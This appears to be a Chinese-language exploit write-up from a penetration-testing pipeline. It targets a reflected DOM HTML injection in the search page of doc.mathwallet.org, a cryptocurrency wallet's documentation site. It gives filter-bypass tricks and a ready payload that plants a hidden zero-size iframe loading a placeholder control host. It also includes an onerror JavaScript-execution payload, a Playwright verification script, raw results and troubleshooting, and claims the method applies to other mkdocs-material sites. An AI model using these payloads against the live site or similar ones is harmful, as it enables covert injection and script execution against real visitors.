# doc.mathwallet.org 搜索 ?q= 反射型 DOM HTML 注入

## 结论

doc.mathwallet.org（官方 API 文档站，GitHub Pages + mkdocs-material 9.5.17）的搜索界面把 URL 参数 `q`
读入后，在“缺词(Missing)”建议模板中执行：

```js
del.innerHTML += term
```

`term` 就是用户查询词，未经转义进入 innerHTML ⇒ 反射型 DOM HTML 注入 / 任意标签注入。
响应头无 `Content-Security-Policy`、无 `X-Frame-Options`，注入的跨站 iframe 会被真实加载并发出请求。

同类站点判定：只要能打开 `?q=` 且响应无 CSP，即可套用；mkdocs-material 各版本需先确认缺词模板是否已转义。

## 前置条件

1. 目标可达，匿名访问，无需账号/Cookie/自定义头。
2. 站点前端为 mkdocs-material（`/search/search_index.json` 可取、assets 里带 material）。
3. 受害者浏览器执行 JS，且搜索模态框因 `?q=` 自动打开并渲染搜索结果。
4. 目标未下发拦 `frame-src` 的 CSP。

## 预处理器限制与绕过

search worker 对 q 的处理（决定载荷形状）：

- 全局删除双引号 `"`；
- 按 `\s+` 切词，term 再按 `[\s\-]+` 拆分；
- 把 `:` 替换成空格。

⇒ 载荷中不能有字面 `"`、空白、`:`、`-`。绕过三件套：

| 需要 | 写法 |
|---|---|
| 属性值引号 | 单引号 `'...'` |
| 属性之间的空白 | 不写。闭合引号后紧跟属性名，触发浏览器 missing-whitespace-between-attributes 重解析；tag 名后用 `/` 分隔（`<iframe/id='...'src='...'>`） |
| 属性值内的空格/冒号/连字符 | HTML 实体 `&#32;` `&#58;` `&#45;`（worker 不破坏，浏览器解析时才解码） |

## 载荷（q 的原始值，整体 URL-encode 后放入 ?q=）

```text
math <iframe/id='__control&#32;channelframe'src='https&#58;//<CONTROL_HOST>/s/<ID>'style='position&#58;fixed;width&#58;0;height&#58;0;left&#58;&#45;1000px;border&#58;0'></iframe>
```

解码后等价于：

```html
<iframe id="__control channelframe" src="https://<CONTROL_HOST>/s/<ID>"
        style="position:fixed;width:0;height:0;left:-1000px;border:0"></iframe>
```

- `position:fixed` + 0×0 + `left:-1000px` ⇒ 静默、不占布局；
- 一次载荷在缺词列表中重复渲染，实测同页生成 **18 个** iframe，同时放大对控制端/载荷端的请求。

JS 执行对照载荷：

```text
math <img/src='x'onerror='window.__zzqdoc=42'>
```

## 验证（必须用浏览器，curl 看不到注入结果）

```python
import urllib.parse
from playwright.sync_api import sync_playwright

TARGET = "https://doc.mathwallet.org"
payload = ("math <iframe/id='__control&#32;channelframe'"
           "src='https&#58;//<CONTROL_HOST>/s/<ID>'"
           "style='position&#58;fixed;width&#58;0;height&#58;0;left&#58;&#45;1000px;border&#58;0'></iframe>")
url = TARGET + "/?q=" + urllib.parse.quote(payload)

with sync_playwright() as p:
    b = p.chromium.launch(args=["--no-sandbox"])
    page = b.new_page(ignore_https_errors=True)
    reqs = []
    page.on("request", lambda r: reqs.append(r.url))
    page.goto(url, wait_until="load")
    page.wait_for_timeout(3000)
    print(page.evaluate("""() => {
      const fs = [...document.querySelectorAll('iframe')];
      const f = fs[0];
      return {n: fs.length,
              id: f && f.id,
              src: f && f.getAttribute('src'),
              style: f && f.getAttribute('style'),
              w: f && f.offsetWidth, h: f && f.offsetHeight,
              parent: f && f.parentElement.tagName,
              docH: document.documentElement.scrollHeight};
    }"""))
    print([u for u in reqs if "<CONTROL_HOST>" in u])
    b.close()
```

通过判据：

- `n >= 1`（实测 18）；
- `id` / `src` / `style` 与载荷解码后逐字节一致；
- `w == 0 && h == 0`，`parent == "DEL"`，`docH` 与无载荷基线相同（实测 800）；
- network 中出现对 `<CONTROL_HOST>` 的真实请求。

JS 执行判据：同法打开 img 对照载荷后 `page.evaluate("window.__zzqdoc")` 返回 `42`。

## 原始验证数据（task#251 / finding#330）

1. 基线：`GET /?q=math%20marker` → `HTTP/2 200`，`content-length: 20418`，
   `content-type: text/html; charset=utf-8`，`server: GitHub.com`，无 CSP / 无 XFO。
2. iframe 载荷：`iframeCount=18`；每个 `id="__control channelframe"`、
   `getAttribute('src')="https://<CONTROL_HOST>/s/<ID>"`、
   `getAttribute('style')="position:fixed;width:0;height:0;left:-1000px;border:0"`、
   `offsetWidth=0 offsetHeight=0`、`rect={0,0}`、`display=block`、`parent=DEL`；
   移除全部 iframe 前后 `documentElement.scrollHeight=800/800`（无布局位移）；
   network 记录 18 条真实 GET 到控制端（控制端自身回 522，属源站外部阻断，不代表注入失败）。
3. JS 对照：`?q=math <img/src='x'onerror='window.__zzqdoc=42'>` → `window.__zzqdoc === 42`，
   DOM `<del><img src="x" onerror="window.__zzqdoc=42"></del>`。
4. 纯反射：无服务端写入、无持久化，无需清理/恢复。

## 失败排查

- curl 看到 HTML 里没有 iframe：正常。注入发生在 DOM，搜索 worker 异步渲染，必须浏览器 + 等待。
- 没有搜索框：q 为空或 JS 未执行；`?q=` 非空才会自动打开 modal。
- 载荷被吃掉：检查是否混入字面 `"` / 空格 / `:` / `-`。
- 注入成立但 iframe 无请求：先看 network，区分“注入失败”与“控制端不可达”。
- 新版 mkdocs-material 已对缺词转义 ⇒ 该面关闭，换判据。